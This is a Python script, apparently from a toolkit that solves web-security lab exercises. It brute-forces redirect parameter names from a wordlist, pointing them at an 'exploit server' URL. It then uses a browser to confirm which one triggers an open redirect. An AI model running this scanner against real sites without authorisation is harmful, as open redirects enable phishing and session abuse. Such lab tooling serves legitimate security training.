from __future__ import annotations

import argparse
import json
import sys
from dataclasses import dataclass
from pathlib import Path

from ..browser import launch
from ..client import base_parser, origin

PARAMS = json.loads((Path(__file__).parent / "data" / "params.json").read_text())


@dataclass
class Hit:
    param: str
    url: str


def arg_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", help="redirect target (exploit server URL)")
    ap.add_argument("--path", default="/post?postId=1", help="page the redirect sink reads from")
    ap.add_argument("--param", help="pin one redirect parameter (default: try the wordlist)")
    ap.add_argument("--click", default="text=Back to Blog")
    ap.add_argument("--headful", action="store_true")
    return ap


def solve(args: argparse.Namespace) -> Hit | None:
    lab = origin(args.url)
    target = origin(args.exploit) + "/"

    def click(page):
        try:
            page.click(args.click, timeout=2000)
        except Exception:
            pass

    with launch(lab, session=args.session, headless=not args.headful) as browser:
        for param in [args.param] if args.param else PARAMS:
            url = f"{args.path}&{param}={target}"
            if browser.landed(url, target, after=click):
                return Hit(param, lab + url)
    return None


def report(hit: Hit | None) -> None:
    if hit is None:
        sys.exit("no redirect fired; check --path / --param / --click")
    print("param:", hit.param)
    print("url:  ", hit.url)


def main() -> None:
    report(solve(arg_parser().parse_args()))


if __name__ == "__main__":
    main()
